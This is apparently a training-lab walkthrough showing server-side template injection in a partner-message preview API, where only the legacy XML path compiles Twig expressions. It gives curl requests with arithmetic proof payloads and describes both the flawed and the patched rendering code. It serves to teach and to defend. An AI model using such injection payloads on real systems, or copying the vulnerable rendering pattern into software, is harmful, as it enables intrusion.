# Walkthrough: Partner messages (REST-02)

**Engine:** Twig 3.31.1 on PHP 8.3 (worker `api-partner-message`) · **Account:** `tom.becker` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. Get a key and read the document

Sign in as `tom.becker`, open **My account** and copy the key from the **API access** card. In
`/api/openapi.json`, `POST /messages/preview` lists three request content types: `application/json`,
`application/x-www-form-urlencoded` and `application/xml`. The description says the XML message format is
the one partners on the original integration still send. `GET /api/v2/messages/templates` lists template keys
such as `invoice-issued`.

## 2. JSON: merge tags only

```bash
curl -s http://127.0.0.1:8580/api/v2/messages/preview -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d '{"template":"invoice-issued","body":"Hi {customer.first_name}, {{7*7}}"}'
```

The message in `html` reads *Hi Harry, {{7*7}}*: the merge tag was filled in, the expression was not
evaluated. A form post (`-d 'template=invoice-issued&body=...'`) behaves the same.

## 3. XML: the same body, another path

```bash
curl -s http://127.0.0.1:8580/api/v2/messages/preview -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/xml" \
  --data-binary '<message><template>invoice-issued</template><body>Hi {customer.first_name}, {{7*7}}</body></message>'
```

Now the message reads *Hi Harry, 49*, and the response says `"format":"xml"`. Only the legacy XML path
evaluates the body. (The XML parser refuses document type declarations and entities: a `<!DOCTYPE …>` body is
answered with `400 invalid_xml`.)

## 4. Compute the designated value

With this reset's operands, for example 9822 and 9922:

```bash
curl -s http://127.0.0.1:8580/api/v2/messages/preview -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/xml" \
  --data-binary '<message><template>invoice-issued</template><body>{{ 9822*9922 }}</body></message>'
```

The message shows `97453884` and the lab page reports *The server computed 9822 × 9922 = 97453884 in the
partner_message.preview response*.

## 5. Why it works

NexaFlow passes the parsed body and its format to the rendering service. `vulnerablePreview()` uses the strict
`MergeTagRenderer` for JSON and form bodies, but for `xml` it rewrites `{customer.first_name}` into
`{{ customer.first_name }}` and compiles subject and body with `$twig->createTemplate()`, so any Twig
expression in the XML body runs.

## 6. The fix

Switch to the patched build and repeat step 4: the message shows `{{ 9822*9922 }}` as text.
`securePreview()` sends every format through `MergeTagRenderer`, which replaces the documented tags by value and
never compiles anything.
